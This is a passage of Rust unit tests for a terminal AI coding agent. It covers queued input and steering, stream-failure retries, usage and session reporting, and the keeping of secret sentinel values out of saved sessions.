    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].content, "Partial answer remains visible.");
    let paired = state.messages[0]
        .tool_calls
        .as_ref()
        .expect("completed and cancelled calls stay paired");
    assert_eq!(paired.len(), 2);
    assert_eq!(paired[0].id, "completed");
    assert_eq!(paired[0].output.as_deref(), Some("done"));
    assert_eq!(paired[0].status, ToolStatus::Done);
    assert_eq!(paired[1].id, "interrupted");
    assert_eq!(paired[1].output.as_deref(), Some("Cancelled"));
    assert_eq!(paired[1].status, ToolStatus::Error);
    assert!(state.messages[0].response_items.is_empty());
    assert!(agent::AgentClient::build_messages(None, &state.messages, None, &[]).is_ok());
}

#[test]
fn failed_and_cancelled_turns_do_not_drain_queue() {
    for outcome in [
        activity::TurnOutcome::Failed,
        activity::TurnOutcome::Cancelled,
    ] {
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        state.input_queue.enqueue("keep queued");
        state.turn_lifecycle.begin();
        match outcome {
            activity::TurnOutcome::Failed => state.turn_lifecycle.fail(),
            activity::TurnOutcome::Cancelled => state.turn_lifecycle.cancel(),
            _ => unreachable!(),
        }
        let (tx, _rx) = mpsc::unbounded_channel();
        let mut cancel_handle = None;
        let temporary = tempfile::TempDir::new().unwrap();
        let session_store = session::SessionStore::new(temporary.path());

        assert!(!drain_next_queued_input(
            &mut state,
            &CaConfig::default(),
            &session_store,
            &tx,
            &mut cancel_handle,
        ));
        assert_eq!(state.input_queue.len(), 1);
        assert!(cancel_handle.is_none());
    }
}

#[test]
fn restored_queued_drafts_remain_visible_and_do_not_auto_drain() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let queued = crate::queue::PendingInput {
        id: uuid::Uuid::new_v4(),
        text: "review this restored draft".into(),
        created_at: chrono::Utc::now(),
        delivery: crate::queue::QueueDelivery::Plain,
    };
    let mut loaded = session::SessionV2::new("restored queue", "", "local", "model", Vec::new());
    loaded.queued_inputs = vec![queued.clone()];

    apply_loaded_session(&mut state, loaded);

    assert_eq!(state.input_queue.len(), 1);
    assert_eq!(state.input_queue.front(), Some(&queued));
    assert!(state.restored_queue_ids.contains(&queued.id));
    assert!(state.pending_input_action.is_none());
    assert!(!state.turn_lifecycle.is_active());
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("review with /queue"));

    state.turn_lifecycle.begin();
    {
        state.baseline_local_turn();
        state.turn_lifecycle.complete();
    }
    state.outcome_tracker.record_assistant_turn();
    let temporary = tempfile::TempDir::new().unwrap();
    let store = session::SessionStore::new(temporary.path());
    let (tx, _rx) = mpsc::unbounded_channel();
    let mut cancel_handle = None;
    assert!(!drain_next_queued_input(
        &mut state,
        &CaConfig::default(),
        &store,
        &tx,
        &mut cancel_handle,
    ));
    assert_eq!(state.input_queue.persisted_items(), [queued]);
    assert!(cancel_handle.is_none());
}

#[test]
fn queued_steer_is_injected_at_the_tool_boundary() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state
        .input_queue
        .enqueue_with_delivery("one", queue::QueueDelivery::Steer);
    state.input_queue.enqueue("plain follow-up");
    state
        .input_queue
        .enqueue_with_delivery("two", queue::QueueDelivery::Steer);
    inject_queued_steers(&mut state);
    assert_eq!(state.messages.len(), 1);
    assert_eq!(
        state.messages[0].content,
        crate::steer::wrap_steer("one\n\ntwo")
    );
    assert_eq!(state.messages[0].role, Role::User);
    assert_eq!(state.input_queue.len(), 1);
    assert_eq!(state.input_queue.front().unwrap().text, "plain follow-up");
    assert_eq!(
        state.input_queue.front().unwrap().delivery,
        queue::QueueDelivery::Plain
    );
    assert!(!state.turn_lifecycle.is_active());
}

#[test]
fn steer_model_text_wraps_a_mid_turn_message_and_names_the_interrupt() {
    let wrapped = steer_model_text("look here", true);
    assert!(wrapped.contains("while you were working"));
    assert!(wrapped.contains("look here"));
    assert!(wrapped.contains("Answer the user first"));
    assert!(wrapped.contains("interrupt") || wrapped.contains("interrupted"));
    let long = "a".repeat(30_000);
    let cut = steer_model_text(&long, false);
    assert!(cut.contains('a'));
    assert!(!cut.contains(&"a".repeat(26_000)));
}

#[tokio::test]
async fn queue_drain_merges_plain_follow_ups_into_one_model_body() {
    let temporary = tempfile::TempDir::new().unwrap();
    let store = session::SessionStore::new(temporary.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.automatic_task_breakdown = false;
    state.input_queue.enqueue("one").unwrap();
    state.input_queue.enqueue("two").unwrap();
    state.input_queue.enqueue("three").unwrap();
    state.input_queue.enqueue("!ls").unwrap();
    state.turn_lifecycle.begin();
    {
        state.baseline_local_turn();
        state.turn_lifecycle.complete();
    }
    state.outcome_tracker.record_assistant_turn();
    let (tx, _rx) = mpsc::unbounded_channel();
    let mut cancel_handle = None;
    assert!(drain_next_queued_input(
        &mut state,
        &CaConfig::default(),
        &store,
        &tx,
        &mut cancel_handle,
    ));
    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].content, "one\n\ntwo\n\nthree");
    assert!(state.messages[0].content.contains("one"));
    assert!(state.messages[0].content.contains("two"));
    assert!(state.messages[0].content.contains("three"));
    assert_eq!(state.input_queue.len(), 1);
    assert_eq!(state.input_queue.front().unwrap().text, "!ls");
}

#[test]
fn queue_save_round_trips_order_and_failed_drain_restores_the_draft() {
    let temporary = tempfile::TempDir::new().unwrap();
    let store = session::SessionStore::new(temporary.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.automatic_task_breakdown = false; // This fixture owns direct queue commit semantics.
    let first = state.input_queue.enqueue("first").unwrap();
    let second = state.input_queue.enqueue("second").unwrap();
    save_current_session(&mut state, &store).unwrap();
    let saved = store
        .load(&state.current_session.as_ref().unwrap().id.to_string())
        .unwrap();
    assert_eq!(
        saved
            .queued_inputs
            .iter()
            .map(|input| input.id)
            .collect::<Vec<_>>(),
        [first, second]
    );

    let blocked_root = temporary.path().join("not-a-directory");
    std::fs::write(&blocked_root, "block session writes").unwrap();
    let blocked = session::SessionStore::new(blocked_root);
    state.turn_lifecycle.begin();
    {
        state.baseline_local_turn();
        state.turn_lifecycle.complete();
    }
    state.outcome_tracker.record_assistant_turn();
    let messages_before = serde_json::to_string(&state.messages).unwrap();
    let (tx, _rx) = mpsc::unbounded_channel();
    let mut cancel_handle = None;

    assert!(!drain_next_queued_input(
        &mut state,
        &CaConfig::default(),
        &blocked,
        &tx,
        &mut cancel_handle,
    ));
    assert_eq!(state.input_queue.front().unwrap().id, first);
    assert_eq!(
        serde_json::to_string(&state.messages).unwrap(),
        messages_before
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("Queue save failed"));
    assert!(cancel_handle.is_none());
}

#[test]
fn provider_failure_preserves_partial_text_without_unresolved_tools() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "inspect this".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.active_turn_start_message_count = Some(0);
    state.turn_lifecycle.begin();
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        usage_handle: crate::usage::UsageHandle::test_handle(),
        content: "I found a partial result".into(),
        tool_calls: vec![PartialToolCall {
            index: 0,
            id: Some("unfinished".into()),
            name: Some("read_file".into()),
            arguments: "{\"path\":".into(),
        }],
        thinking: None,
        last_usage: None,
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });

    apply_stream_failure(
        &mut state,
        "test",
        &agent::stream::ProviderError::PrematureEof,
    );

    assert_eq!(state.turn_lifecycle.outcome, activity::TurnOutcome::Failed);
    assert_eq!(state.retry_boundary, Some(RetryBoundary::replay(0)));
    assert_eq!(state.messages.len(), 2);
    assert_eq!(state.messages[1].content, "I found a partial result");
    assert!(state.messages[1].tool_calls.is_none());
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("Output interrupted (test · stream ended early)"));
}

#[test]
fn provider_failure_retry_preserves_resolved_tools_and_drops_failed_partial_text() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_name = "resolved tool retry".into();
    state.cwd = temp.path().display().to_string();
    state.current_model = Some(ModelInfo {
        id: "retry-model".into(),
        provider: "retry-provider".into(),
        display_name: "Retry Model".into(),
    });
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "inspect and update".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(vec![
                ToolCall {
                    observation: None,
                    output_source: None,
                    arguments_retrieved_spans: Vec::new(),
                    id: "delegated".into(),
                    name: "delegate_mechanistic".into(),
                    arguments: r#"{"actions":[{"kind":"git_status_summary"}]}"#.into(),
                    status: ToolStatus::Done,
                    output: Some(r#"{"status":"completed","receipt":{"digest":"abc"}}"#.into()),
                    started_at: None,
                },
                ToolCall {
                    observation: None,
                    output_source: None,
                    arguments_retrieved_spans: Vec::new(),
                    id: "mutated".into(),
                    name: "write_file".into(),
                    arguments: r#"{"path":"tracked.txt","content":"updated"}"#.into(),
                    status: ToolStatus::Done,
                    output: Some("Updated tracked.txt".into()),
                    started_at: None,
                },
                ToolCall {
                    observation: None,
                    output_source: None,
                    arguments_retrieved_spans: Vec::new(),
                    id: "denied".into(),
                    name: "run_command".into(),
                    arguments: r#"{"command":"false"}"#.into(),
                    status: ToolStatus::Error,
                    output: Some("Denied by policy".into()),
                    started_at: None,
                },
            ]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.active_turn_start_message_count = Some(0);
    state.turn_lifecycle.begin();
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        usage_handle: crate::usage::UsageHandle::test_handle(),
        content: "This partial conclusion must not be retried".into(),
        tool_calls: Vec::new(),
        thinking: None,
        last_usage: None,
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });

    apply_stream_failure(
        &mut state,
        "test",
        &agent::stream::ProviderError::PrematureEof,
    );
    assert_eq!(
        state.retry_boundary,
        Some(RetryBoundary::continuation(0, 2))
    );
    assert_eq!(state.messages.len(), 3);

    prepare_retry_branch(&mut state, &store).unwrap();

    assert_eq!(state.messages.len(), 2);
    assert_eq!(state.messages[0].content, "inspect and update");
    assert_eq!(state.messages[1].tool_calls.as_ref().unwrap().len(), 3);
    assert!(state
        .messages
        .iter()
        .all(|message| !message.content.contains("partial conclusion")));
    assert!(state.turn_lifecycle.is_active());
    assert_eq!(state.active_turn_start_message_count, Some(0));
    assert!(state.retry_boundary.is_none());
    assert_eq!(
        state
            .current_model
            .as_ref()
            .map(|model| (model.provider.as_str(), model.id.as_str())),
        Some(("retry-provider", "retry-model"))
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("provider continuation"));

    let parent = state
        .current_session
        .as_ref()
        .unwrap()
        .parent
        .as_ref()
        .unwrap();
    let source = store.load(&parent.session_id.to_string()).unwrap();
    assert_eq!(source.messages.len(), 3);
    assert!(source.messages[2].content.contains("partial conclusion"));
}

#[test]
fn no_session_retry_preserves_resolved_tools_without_storage() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = temp.path().join("sessions");
    let store = session::SessionStore::new(&sessions);
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.run_capabilities =
        runtime::RunCapabilities::for_run(&runtime::ActiveProfile::Default, true);
    state.cwd = temp.path().display().to_string();
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "delegate once".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "delegated".into(),
                name: "delegate_mechanistic".into(),
                arguments: "{}".into(),
                status: ToolStatus::Done,
                output: Some(r#"{"status":"completed"}"#.into()),
                started_at: None,
            }]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.retry_boundary = Some(RetryBoundary::continuation(0, 2));

    prepare_retry_branch(&mut state, &store).unwrap();

    assert_eq!(state.messages.len(), 2);
    assert_eq!(
        state.messages[1].tool_calls.as_ref().unwrap()[0]
            .output
            .as_deref(),
        Some(r#"{"status":"completed"}"#)
    );
    assert!(state.turn_lifecycle.is_active());
    assert!(!sessions.exists());
}

#[test]
fn active_stream_usage_finishes_once_with_safe_provider_model_identity() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let handle =
        state
            .usage_ledger
            .lock()
            .unwrap()
            .begin(usage::UsageKind::MainTurn, "safe", "safe-model");
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: "response text must not enter usage".into(),
        tool_calls: Vec::new(),
        thinking: Some("reasoning text must not enter usage".into()),
        last_usage: Some(agent::stream::UsageInfo {
            prompt_tokens: 12,
            completion_tokens: 3,
            total_tokens: 15,
            cached_prompt_tokens: Some(4),
            cache_write_tokens: None,
            reasoning_tokens: Some(1),
            response_metadata: None,
            cache_usage_override: None,
        }),
        usage_handle: handle,
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });

    finish_active_usage(&state, usage::UsageOutcome::Completed);
    finish_active_usage(&state, usage::UsageOutcome::Failed);

    let snapshot = state.usage_ledger.lock().unwrap().snapshot();
    assert_eq!(snapshot.records.len(), 1);
    assert_eq!(snapshot.records[0].outcome, usage::UsageOutcome::Completed);
    let debug = format!("{snapshot:?}");
    assert!(debug.contains("safe-model"));
    assert!(!debug.contains("response text"));
    assert!(!debug.contains("reasoning text"));
}

#[test]
fn transcript_completion_metadata_updates_only_the_final_annotation() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let turn_id = uuid::Uuid::parse_str("51515151-5151-4151-8151-515151515151").unwrap();
    state.active_agent_turn_id = Some(turn_id);
    state.current_model = Some(ModelInfo {
        id: "mimo-v2.5-pro".into(),
        provider: "mimo".into(),
        display_name: "MiMo".into(),
    });
    let first = chrono::DateTime::from_timestamp(1, 0).unwrap();
    let final_message = chrono::DateTime::from_timestamp(2, 0).unwrap();
    record_transcript_annotation(&mut state, first, None);
    record_transcript_annotation(
        &mut state,
        final_message,
        Some(std::time::Duration::from_millis(651)),
    );
    assert!(record_turn_completion_annotation(
        &mut state,
        activity::TurnCompletion {
            outcome: activity::TurnOutcome::Cancelled,
            duration: std::time::Duration::from_millis(1_400),
            was_paused: false,
        },
    ));

    assert_eq!(state.transcript_annotations[0].total_turn_duration_ms, None);
    assert_eq!(state.transcript_annotations[0].terminal_outcome, None);
    let final_annotation = &state.transcript_annotations[1];
    assert_eq!(final_annotation.provider.as_deref(), Some("mimo"));
    assert_eq!(final_annotation.model.as_deref(), Some("mimo-v2.5-pro"));
    assert_eq!(final_annotation.reasoning_duration_ms, Some(651));
    assert_eq!(final_annotation.total_turn_duration_ms, Some(1_400));
    assert_eq!(
        final_annotation.terminal_outcome,
        Some(crate::app::TranscriptTurnOutcome::Cancelled)
    );
}

#[test]
fn transcript_completion_metadata_never_invents_missing_or_active_values() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.active_agent_turn_id = Some(uuid::Uuid::new_v4());
    assert!(!record_turn_completion_annotation(
        &mut state,
        activity::TurnCompletion {
            outcome: activity::TurnOutcome::Completed,
            duration: std::time::Duration::from_secs(1),
            was_paused: false,
        },
    ));
    record_transcript_annotation(&mut state, chrono::Utc::now(), None);
    assert!(!record_turn_completion_annotation(
        &mut state,
        activity::TurnCompletion {
            outcome: activity::TurnOutcome::InProgress,
            duration: std::time::Duration::from_secs(1),
            was_paused: false,
        },
    ));
    assert_eq!(state.transcript_annotations[0].provider, None);
    assert_eq!(state.transcript_annotations[0].model, None);
    assert_eq!(state.transcript_annotations[0].total_turn_duration_ms, None);
    assert_eq!(state.transcript_annotations[0].terminal_outcome, None);
}

#[test]
fn opaque_provider_state_is_retained_without_becoming_visible_output() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: String::new(),
        tool_calls: Vec::new(),
        thinking: None,
        last_usage: None,
        usage_handle: crate::usage::UsageHandle::test_handle(),
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    let item = crate::agent::stream::ProviderResponseItem::ChatReasoning {
        source: crate::agent::stream::ProviderStateSourceV1::for_test(
            "deepseek",
            agent::ProviderProtocol::ChatCompletions,
        ),
        content: "opaque continuation sentinel".into(),
    };
    let delta = agent::ChatDelta::ResponseItem(item.clone());

    assert!(!provider_event_has_usable_output(&delta));
    handle_stream_delta(&mut state, delta);

    let streaming = state.streaming.as_ref().unwrap();
    assert_eq!(streaming.response_items, vec![item]);
    assert!(streaming.content.is_empty());
    assert!(streaming.thinking.is_none());
}

#[test]
fn paused_goal_still_charges_its_in_flight_request_but_not_later_user_turns() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let mut goal = goal::GoalState::start(
        "finish the recorded task".into(),
        goal::GoalLimits::from_config(goal::GoalConfig::default()).unwrap(),
        chrono::Utc::now(),
    )
    .unwrap();
    assert!(goal.pause(goal::GoalPauseReason::User, chrono::Utc::now()));
    state.goal_state = Some(goal);
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: String::new(),
        tool_calls: Vec::new(),
        thinking: None,
        last_usage: Some(agent::stream::UsageInfo {
            prompt_tokens: 12,
            completion_tokens: 3,
            total_tokens: 15,
            cached_prompt_tokens: None,
            cache_write_tokens: None,
            reasoning_tokens: None,
            response_metadata: None,
            cache_usage_override: None,
        }),
        usage_handle: crate::usage::UsageHandle::test_handle(),
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });

    state.active_turn_start_message_count = Some(0);
    observe_goal_turn_usage(&mut state);
    assert_eq!(
        state.goal_state.as_ref().unwrap().combined_provider_tokens,
        0
    );

    state.active_turn_start_message_count = None;
    observe_goal_turn_usage(&mut state);
    assert_eq!(
        state.goal_state.as_ref().unwrap().combined_provider_tokens,
        15
    );
}

#[test]
fn usage_command_opens_a_point_in_time_process_report() {
    let temp = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(temp.path().join("config.toml"));
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let config = CaConfig::default();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.usage_ledger.lock().unwrap().push_test_record(
        usage::UsageKind::ProviderProbe,
        "local",
        "model",
        std::time::Duration::from_millis(5),
        None,
        usage::UsageOutcome::Failed,
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Usage,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );

    let modal = state.usage_modal.as_ref().expect("usage modal");
    assert!(!state.pager_open);
    assert_eq!(modal.limit_title, "Usage limit");
    assert_eq!(modal.limit_percent, None);
    assert_eq!(
        modal.limit_reset.as_deref(),
        Some("Loading configured provider accounts…")
    );
    assert!(modal.limit_body.contains("This process  1 requests"));
    assert!(!modal.limit_body.contains("Provider account"));
    assert!(state.provider_usage_requested);
    assert!(state.provider_usage_running);

    state.provider_usage_requested = false;
    state.provider_usage_running = false;
    let official = runtime::RuntimePaths::discover().ok().and_then(|paths| {
        pricing::PricingStore::for_paths(&paths, &state.active_profile)
            .load()
            .ok()
    });
    let key = provider_usage::query_key(&config, official.as_ref());
    state.provider_usage_cache.store(
        key,
        std::time::Instant::now(),
        provider_usage::ProviderAccountReport {
            queried_at: chrono::Utc::now(),
            entries: Vec::new(),
        },
    );
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Usage,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(!state.provider_usage_requested);
    assert!(!state.provider_usage_running);
    let cached = state.usage_modal.as_ref().expect("usage modal");
    assert_eq!(cached.limit_title, "Usage limit");
    assert_eq!(cached.limit_percent, None);
    assert_eq!(
        cached.limit_reset.as_deref(),
        Some("No configured providers")
    );
    assert!(cached.limit_body.contains("This process"));
}

#[test]
fn session_command_separates_history_from_current_sitting_metrics() {
    let temp = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(temp.path().join("config.toml"));
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let config = CaConfig::default();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_name = "Recovered work".into();
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "model".into(),
        display_name: "model".into(),
    });
    state.status_git_branch = Some("master".into());
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "historical request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "call-1".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Running,
                output: None,
                started_at: Some(chrono::Utc::now()),
            }]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    ensure_session_identity(&mut state);
    let public_id = session::public_session_id(state.current_session.as_ref().unwrap().id);
    state.turn_lifecycle.begin();
    apply_tool_result(&mut state, "call-1", "contents", ToolStatus::Done);
    state
        .session_sitting
        .record_completion(activity::TurnCompletion {
            outcome: activity::TurnOutcome::Completed,
            duration: std::time::Duration::from_secs(65),
            was_paused: false,
        });
    state.usage_ledger.lock().unwrap().push_test_record(
        usage::UsageKind::MainTurn,
        "local",
        "model",
        std::time::Duration::from_millis(5),
        Some(agent::stream::UsageInfo {
            prompt_tokens: 20,
            completion_tokens: 6,
            total_tokens: 26,
            cached_prompt_tokens: Some(5),
            cache_write_tokens: Some(3),
            reasoning_tokens: Some(2),
            response_metadata: None,
            cache_usage_override: None,
        }),
        usage::UsageOutcome::Completed,
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Session,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );

    assert!(state.pager_open);
    assert!(state.pager_content.contains("Conversation history"));
    assert!(state.pager_content.contains("Session: Recovered work"));
    assert!(state
        .pager_content
        .contains(&format!("Identifier: {public_id}")));
    assert!(state
        .pager_content
        .contains(&format!("Continue: ca -s {public_id}")));
    assert!(state.pager_content.contains("Branch: master"));
    assert!(state.pager_content.contains("Messages: 2"));
    assert!(state.pager_content.contains("This sitting"));
    assert!(state.pager_content.contains("Worked time: 1m 05s"));
    assert!(state.pager_content.contains("read_file: 1"));
    assert!(state
        .pager_content
        .contains("input: 20 total · 15 new · 5 cached · 25.0% hit"));
    assert!(state.pager_content.contains("reasoning output: 2"));

    state.status_git_branch = None;
    assert!(!session_report(&state, &config).contains("Branch:"));

    state.run_capabilities.session_persistence = false;
    assert!(session_report(&state, &config)
        .contains("Continue: unavailable (session persistence disabled)"));
    state.run_capabilities.session_persistence = true;

    state.pager_open = false;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Session,
            args: "unexpected".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(!state.pager_open);
    assert_eq!(state.status_message.as_deref(), Some("Usage: /session"));
}

#[test]
fn session_exit_handoff_matches_mimocode_shape_and_omission_boundaries() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    assert_eq!(session_exit_handoff(&state), None);

    state.session_name = "Focused stabilization".into();
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "keep working".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    ensure_session_identity(&mut state);
    let public_id = session::public_session_id(state.current_session.as_ref().unwrap().id);
    assert_eq!(
        session_exit_handoff(&state),
        Some(format!(
            "\n Session   Focused stabilization\n Continue  ca -s {public_id}\n"
        ))
    );

    state.session_name = format!("safe\u{1b}[31m red\n{}", "界".repeat(30));
    let handoff = session_exit_handoff(&state).unwrap();
    let title = handoff
        .lines()
        .nth(1)
        .unwrap()
        .trim_start_matches(" Session   ");
    assert!(!title.contains('\n'));
    assert!(unicode_width::UnicodeWidthStr::width(title) <= 50);
    assert!(title.ends_with('…'));

    state.run_capabilities.session_persistence = false;
    assert_eq!(session_exit_handoff(&state), None);
    state.run_capabilities.session_persistence = true;
    state.messages.clear();
    assert_eq!(session_exit_handoff(&state), None);
}

#[test]
fn session_sitting_resets_on_clear_and_successful_resume() {
    let temp = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(temp.path().join("config.toml"));
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let config = CaConfig::default();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state
        .session_sitting
        .record_tool(1, "old", "read_file", ToolStatus::Done);
    state
        .expanded_blocks
        .push(crate::app::TranscriptBlockKey::tool_calls("old").expect("stable test id"));
    state.usage_ledger.lock().unwrap().push_test_record(
        usage::UsageKind::MainTurn,
        "local",
        "old",
        std::time::Duration::from_millis(1),
        None,
        usage::UsageOutcome::Completed,
    );
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Clear,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.session_sitting.tool_total(), 0);
    assert!(state.expanded_blocks.is_empty());
    assert!(state
        .usage_ledger
        .lock()
        .unwrap()
        .snapshot_since(state.session_sitting.usage_cursor())
        .snapshot
        .records
        .is_empty());

    state
        .session_sitting
        .record_tool(2, "new", "glob", ToolStatus::Error);
    let loaded = session::SessionV2::new(
        "resumed",
        "",
        "local",
        "model",
        vec![Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "history".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        }],
    );
    apply_recent_session(
        &mut state,
        session::RecentSessionLoad {
            session: loaded,
            storage_key: "resumed".into(),
            storage_generation: None,
            start_index: 0,
            total_messages: 1,
            paged: false,
        },
    );
    assert_eq!(state.session_sitting.tool_total(), 0);
    assert_eq!(state.messages.len(), 1);
}

#[test]
fn request_command_opens_empty_then_latest_safe_process_snapshot() {
    let temp = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(temp.path().join("config.toml"));
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let config = CaConfig::default();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let open = |state: &mut AppState| {
        execute_command_action(
            state,
            tui::commands::CommandAction {
                id: tui::commands::CommandId::Request,
                args: String::new(),
            },
            &sessions,
            &config,
            &store,
        );
    };

    open(&mut state);
    assert!(state.pager_content.contains("No model request"));
    let prepared = crate::request::PreparedModelRequest::new(
        crate::request::RequestKind::MainTurn,
        "local",
        "model",
        vec![agent::client::ChatMessage {
            role: "user".into(),
            content: crate::image_content::ModelContent::text("hello sentinel-request-key"),
            tool_calls: None,
            tool_call_id: None,
            response_items: Vec::new(),
        }],
        Vec::new(),
        agent::client::ChatRequestOptions::default(),
    );
    state
        .request_store
        .record(&prepared, &["sentinel-request-key"]);
    state.pager_open = false;
    open(&mut state);
    assert!(state.pager_open);
    assert!(state.pager_content.contains("Kind: main turn"));
    assert!(state.pager_content.contains("Provider/model: local/model"));
    assert!(!state.pager_content.contains("sentinel-request-key"));

    save_current_session(&mut state, &sessions).unwrap();
    let saved = sessions.list().unwrap().remove(0);
    let persisted = serde_json::to_string(&sessions.load(&saved.storage_key).unwrap()).unwrap();
    assert!(!persisted.contains("sentinel-request-key"));
    assert!(!persisted.contains("Latest prepared request"));
}

#[tokio::test]
async fn main_and_continuation_prepare_typed_requests_before_provider_io() {
    let mut config = CaConfig::default_config();
    // This case checks typed request preparation against the full eligible
    // catalog. Thin discovery is the product default and is covered separately.
    config.agent.tool_discovery = config::ToolDiscoveryMode::Eager;
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: "${CA_REQ053_INTENTIONALLY_MISSING}".into(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "model".into();

    for (active, expected) in [
        (false, crate::request::RequestKind::MainTurn),
        (true, crate::request::RequestKind::ToolContinuation),
    ] {
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        state.active_profile = runtime::ActiveProfile::Bare;
        state.run_capabilities =
            runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
        state.cwd = ".".into();
        state.memory_recall = memory::MemoryRecall::from_records(
            true,
            true,
            &[memory::MemoryRecord::new(
                memory::MemoryScope::User,
                memory::MemoryKind::UserWorkflow,
                "UNRELATED_GLOBAL_LESSON_CANARY",
                memory::MemoryProvenance::Dream,
            )
            .unwrap()],
            &[],
        );
        state.prepared_memory_query = Some((
            "prepare only".into(),
            "UNRELATED_PREPARED_MEMORY_CANARY".into(),
        ));

